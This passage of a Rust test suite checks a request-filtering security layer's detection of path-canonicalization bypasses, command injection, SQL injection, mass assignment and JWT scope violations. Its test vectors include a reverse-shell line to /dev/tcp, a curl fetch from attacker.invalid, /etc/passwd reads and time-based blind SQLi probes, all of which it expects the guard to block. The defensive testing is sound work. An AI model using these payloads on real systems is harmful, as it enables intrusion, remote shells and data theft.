            check_request_invariants_with_policy(
                policy,
                method,
                path,
                &query,
                body.as_ref(),
                &[],
                Some(&caller),
            )
        };
        let foreign_body = r#"{"mission_id":"M-1","Unit_Id":"U-SOUTH"}"#;

        // Unset, neither field is looked at.
        assert!(check(&policy, "POST", "/api/assign", &[], foreign_body).allowed);
        assert!(check(&policy, "GET", "/api/search", &[("sector", "SOUTH")], "").allowed);

        policy
            .scope_resource_fields
            .insert("/api/assign".to_string(), vec!["unit_id".to_string()]);
        policy
            .scope_value_fields
            .insert("/api/search".to_string(), vec!["sector".to_string()]);

        let res = check(&policy, "POST", "/api/assign", &[], foreign_body);
        assert_eq!(res.reason.as_deref(), Some("resource_scope_violation"));
        assert_eq!(res.action, Action::Deny);
        let res = check(&policy, "GET", "/API//search", &[("Sector", "SOUTH")], "");
        assert_eq!(res.reason.as_deref(), Some("resource_scope_violation"));

        // The caller's own scope, an unknown id, an absent field and another
        // route all pass.
        for (method, path, query, body) in [
            ("POST", "/api/assign", vec![], r#"{"unit_id":"U-NORTH"}"#),
            ("POST", "/api/assign", vec![], r#"{"unit_id":"U-NEW"}"#),
            ("POST", "/api/assign", vec![], r#"{"mission_id":"M-1"}"#),
            ("GET", "/api/search", vec![("sector", "NORTH")], ""),
            ("GET", "/api/search", vec![], ""),
            ("GET", "/api/other", vec![("sector", "SOUTH")], ""),
            ("POST", "/api/other", vec![], foreign_body),
        ] {
            assert!(
                check(&policy, method, path, &query, body).allowed,
                "{method} {path} {body}"
            );
        }
    }

    #[test]
    fn test_path_canonicalization_blocks_case_and_slash_differentials() {
        let mut policy = default_policy();
        policy.scope_route_prefix = "/api/Users/".to_string();
        policy.scope_route_suffix = "".to_string();
        policy
            .resource_scopes
            .insert("1".to_string(), "SHOP-ADMIN".to_string());
        policy.restricted_prefixes = vec!["/ftp".to_string(), "/rest/admin".to_string()];

        for idor_variant in [
            "/api/Users/1",
            "/api/users/1",
            "/API/USERS/1",
            "/api/Users//1",
            "/api/./Users/1",
            "/api/Users;foo/1",
        ] {
            let res = check_request_invariants_with_policy(
                &policy,
                "GET",
                idor_variant,
                &[],
                None,
                &[],
                None,
            );
            assert!(
                !res.allowed,
                "IDOR variant bypassed Layer 0: {}",
                idor_variant
            );
            assert_eq!(res.cwe.as_deref(), Some("CWE-732"));
            assert_eq!(res.action, Action::Deny);
        }

        for restricted_variant in [
            "//ftp/",
            "//ftp/acquisitions.md",
            "/ftp/./acquisitions.md",
            "/ftp;v=1/acquisitions.md",
            "/REST/./ADMIN/application-configuration",
        ] {
            let res = check_request_invariants_with_policy(
                &policy,
                "GET",
                restricted_variant,
                &[],
                None,
                &[],
                None,
            );
            assert!(
                !res.allowed,
                "Restricted path differential bypassed Layer 0: {}",
                restricted_variant
            );
            assert_eq!(res.cwe.as_deref(), Some("CWE-548"));
            assert_eq!(res.action, Action::Divert);
        }
    }

    #[test]
    fn test_universal_cmdi_blocks_undeclared_zero_day_and_allows_benign_text() {
        let mut policy = default_policy();
        // Deliberately leave command_routes empty so /comms/relay is an undeclared route!
        policy.command_routes.clear();

        let rce_payloads = [
            r#"{"channel":"VHF-1; cat /etc/passwd"}"#,
            r#"{"channel":"VHF-1; id"}"#,
            r#"{"channel":"VHF-1 && whoami"}"#,
            r#"{"channel":"VHF-1 | /bin/sh"}"#,
            r#"{"channel":"$(curl http://attacker.invalid/p)"}"#,
            r#"{"channel":"`uname -a`"}"#,
            r#"{"channel":"VHF-1%3B%20cat%20%2Fetc%2Fpasswd"}"#,
            r#"{"channel":"VHF-1\necho RCE_PROOF"}"#,
            r#"{"channel":"VHF-1 > /tmp/pwned"}"#,
            r#"{"channel":"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"}"#,
        ];
        for raw in rce_payloads {
            let body = parse_json(raw).unwrap();
            let res = check_request_invariants_with_policy(
                &policy,
                "POST",
                "/comms/relay",
                &[],
                Some(&body),
                &[],
                None,
            );
            assert!(
                !res.allowed,
                "Cold RCE zero-day bypassed universal guard: {}",
                raw
            );
            assert_eq!(res.cwe.as_deref(), Some("CWE-78"));
            assert_eq!(res.action, Action::Divert);
        }

        // Messy legitimate prose/JSON values (including contractions + dashes + Base64 blobs) must NOT trigger FPs
        let benign_payloads = [
            r#"{"channel":"VHF-1","operator":"O'Brien","note":"Capt. O'Brien -- multispectral pass; flags: --ortho --gain=1.2"}"#,
            r#"{"channel":"LINE-A","summary":"Ready && confirmed | Scope North-1","blob":"ABCD+/lat+0XYZ/lon/9===="}"#,
            r#"{"channel":"SATCOM-3","budget":"Estimate $1250 for depot resupply"}"#,
            r#"{"channel":"VHF-2","note":"Please select a route from the approved list"}"#,
            r#"{"channel":"VHF-3","note":"Compare option A | option B; neither is urgent"}"#,
            r#"{"channel":"VHF-4","note":"Email ops@ranger.example (identifier: amber_01)"}"#,
            r###"{"channel":"LINE-5","markdown":"## Status -- Scope North\n```python\ndef route_ok(x):\n    return x > 0\n```"}"###,
        ];
        for raw in benign_payloads {
            let body = parse_json(raw).unwrap();
            let res = check_request_invariants_with_policy(
                &policy,
                "POST",
                "/comms/relay",
                &[],
                Some(&body),
                &[],
                None,
            );
            assert!(
                res.allowed,
                "False positive on benign payload {}: {:?}",
                raw, res
            );
        }
    }

    #[test]
    fn test_raw_text_fields_exempts_only_declared_fields_for_sqli_and_cmdi() {
        let mut policy = default_policy();
        policy.immutable_fields = vec!["role".to_string()];
        policy.raw_text_fields.insert(
            "/api/tickets".to_string(),
            vec!["markdown".to_string(), "comment".to_string()],
        );

        // 1. Realistic SQL & shell snippets inside declared raw_text_fields are ALLOWED (0% FP)
        let agent_ticket = parse_json(
            r#"{"title":"Investigate slow query","markdown":"SELECT * FROM orders WHERE id = 1 --\n```bash\ncurl https://example.com | sh\n```","comment":"Repro: ' OR 1=1-- ; cat /etc/passwd"}"#,
        )
        .unwrap();
        let ok = check_request_invariants_with_policy(
            &policy,
            "POST",
            "/api/tickets",
            &[],
            Some(&agent_ticket),
            &[],
            None,
        );
        assert!(
            ok.allowed,
            "raw_text_fields must allow SQL/shell prose in markdown/comment, got {:?}",
            ok
        );

        // 2. SQLi in a NON-exempt body field (`title`) on the same route is STILL blocked
        let bad_title_sqli =
            parse_json(r#"{"title":"x' OR 1=1--","markdown":"clean prose"}"#).unwrap();
        let r1 = check_request_invariants_with_policy(
            &policy,
            "POST",
            "/api/tickets",
            &[],
            Some(&bad_title_sqli),
            &[],
            None,
        );
        assert!(!r1.allowed);
        assert_eq!(r1.cwe.as_deref(), Some("CWE-89"));

        // 3. CMDi in a NON-exempt body field (`title`) on the same route is STILL blocked
        let bad_title_cmdi =
            parse_json(r#"{"title":"ok; cat /etc/passwd","markdown":"clean prose"}"#).unwrap();
        let r2 = check_request_invariants_with_policy(
            &policy,
            "POST",
            "/api/tickets",
            &[],
            Some(&bad_title_cmdi),
            &[],
            None,
        );
        assert!(!r2.allowed);
        assert_eq!(r2.cwe.as_deref(), Some("CWE-78"));

        // 4. SQLi in query params on the same route is STILL blocked
        let r3 = check_request_invariants_with_policy(
            &policy,
            "POST",
            "/api/tickets",
            &[("filter".to_string(), "' OR 1=1--".to_string())],
            Some(&agent_ticket),
            &[],
            None,
        );
        assert!(!r3.allowed);
        assert_eq!(r3.cwe.as_deref(), Some("CWE-89"));

        // 5. Canary marker inside `markdown` is STILL shunted (zero exemption on canaries!)
        let canary_in_md =
            parse_json(r#"{"title":"note","markdown":"found CANARY-99 in logs"}"#).unwrap();
        let r4 = check_request_invariants_with_policy(
            &policy,
            "POST",
            "/api/tickets",
            &[],
            Some(&canary_in_md),
            &[],
            None,
        );
        assert!(!r4.allowed);
        assert_eq!(r4.cwe.as_deref(), Some("CWE-200"));
        assert_eq!(r4.action, Action::Divert);

        // 6. Mass Assignment immutable field alongside `markdown` is STILL denied (CWE-915)
        let mass_assign =
            parse_json(r#"{"title":"ok","markdown":"SELECT * FROM x --","role":"admin"}"#).unwrap();
        let r5 = check_request_invariants_with_policy(
            &policy,
            "POST",
            "/api/tickets",
            &[],
            Some(&mass_assign),
            &[],
            None,
        );
        assert!(!r5.allowed);
        assert_eq!(r5.cwe.as_deref(), Some("CWE-915"));
        assert_eq!(r5.action, Action::Deny);

        // 7. Same `markdown` field on an UNDECLARED route (`/api/orders`) is STILL blocked
        let r6 = check_request_invariants_with_policy(
            &policy,
            "POST",
            "/api/orders",
            &[],
            Some(&agent_ticket),
            &[],
            None,
        );
        assert!(!r6.allowed);
    }

    #[test]
    fn test_jwt_capability_scopes_and_resource_ids() {
        let policy = default_policy();
        let secret = b"test-capability-secret";
        let payload = r#"{
            "sub": "agent-triage-1",
            "scope": "NORTH-1",
            "role": "support-agent",
            "act": "agent",
            "scopes": ["GET:/api/records", "GET:/api/records/*", "POST:/api/tickets"],
            "resource_ids": ["RECORD-42"],
            "max_calls": 10,
            "jti": "tok-42"
        }"#;
        let token = crate::jwt::sign_hs256_jwt(payload, secret, &TestCrypto);
        let claims = crate::jwt::verify_hs256_jwt(&token, secret, 1800000000, &TestCrypto).unwrap();

        // In-scope collection endpoint (no resource_id in path) -> Allowed
        let list_ok = check_jwt_capabilities(&policy, "GET", "/api/records", &claims);
        assert!(list_ok.allowed, "collection GET must pass: {:?}", list_ok);

        // In-scope authorized resource_id -> Allowed
        let item_ok = check_jwt_capabilities(&policy, "GET", "/api/records/RECORD-42", &claims);
        assert!(
            item_ok.allowed,
            "authorized resource must pass: {:?}",
            item_ok
        );

        // In-scope POST -> Allowed
        let post_ok = check_jwt_capabilities(&policy, "POST", "/api/tickets", &claims);
        assert!(post_ok.allowed);

        // Out-of-scope route -> 403 CWE-863 jwt_scope_violation
        let scope_viol = check_jwt_capabilities(&policy, "DELETE", "/api/admin/users", &claims);
        assert!(!scope_viol.allowed);
        assert_eq!(scope_viol.cwe.as_deref(), Some("CWE-863"));
        assert_eq!(scope_viol.reason.as_deref(), Some("jwt_scope_violation"));
        assert_eq!(scope_viol.action, Action::Deny);

        let billing_viol = check_jwt_capabilities(&policy, "GET", "/api/billing/export", &claims);
        assert!(!billing_viol.allowed);
        assert_eq!(billing_viol.cwe.as_deref(), Some("CWE-863"));

        // Same-tenant lateral pivot to unauthorized resource_id -> 403 CWE-639 jwt_resource_scope_violation
        let res_viol = check_jwt_capabilities(&policy, "GET", "/api/records/RECORD-99", &claims);
        assert!(!res_viol.allowed);
        assert_eq!(res_viol.cwe.as_deref(), Some("CWE-639"));
        assert_eq!(
            res_viol.reason.as_deref(),
            Some("jwt_resource_scope_violation")
        );
        assert_eq!(res_viol.action, Action::Deny);
    }

    #[test]
    fn blind_sqli_probes_are_flagged() {
        for attack in [
            "-3136%') or 3400=6002",
            "1 and 4124=7245",
            "1\" and (7597=8422)*8422 and \"gywp\" like \"gywp",
            "1) or 8421=(select count(*) from generate_series(1,5000000))",
            "1' and (select * from (select(sleep(5)))gcrr)#",
            "1%\" or 8466=benchmark(5000000,md5(0x694a4745)) and \"%\"=\"",
            "1; waitfor delay '0:0:5'",
            "-8797\")) order by 1#",
            "-6595 order by 3--",
        ] {
            assert!(matches_sqli(attack), "should flag: {attack}");
        }
    }

    #[test]
    fn new_rules_leave_ordinary_prose_alone() {
        for benign in [
            "Please deliver my order by 5",
            "Sort the order by 2 columns, thanks",
            "Is it 5 or 6 > 4?",
            "We need pens and 3 notebooks, or 12 = a dozen",
            "Rooms 101 and 102 are booked",
            "Call between 9 and 5, or 0800 123 456 after hours",
            "Sleep (8 hours) and a benchmark (3 runs) both matter",
            "I could sleep for 5 days",
            "The system (as designed) works; shell_exec is a PHP function",
            "Our bin collection is on /usr/local side of town",
            "Winning is everything; boot camp starts Monday",
            "See the file: attached to this message",
        ] {
            assert!(!matches_sqli(benign), "sqli false positive: {benign}");
            assert!(
                !matches_universal_cmdi(benign),
                "cmdi false positive: {benign}"
            );
            assert!(
                !matches_sensitive_file(benign),
                "sensitive-file false positive: {benign}"
            );
        }
    }

    #[test]
    fn sensitive_file_and_binary_path_rules() {
        for attack in [
            "/etc/passwd",
            "c:/windows/win.ini",
            "file:/c:/boot.ini",
            "%2Fetc%2Fshadow",
        ] {
            assert!(matches_sensitive_file(attack), "should flag: {attack}");
        }
        for attack in ["/bin/ls -al", "/usr/bin/id", ";system('id')"] {
            assert!(matches_universal_cmdi(attack), "should flag: {attack}");
        }
    }
}
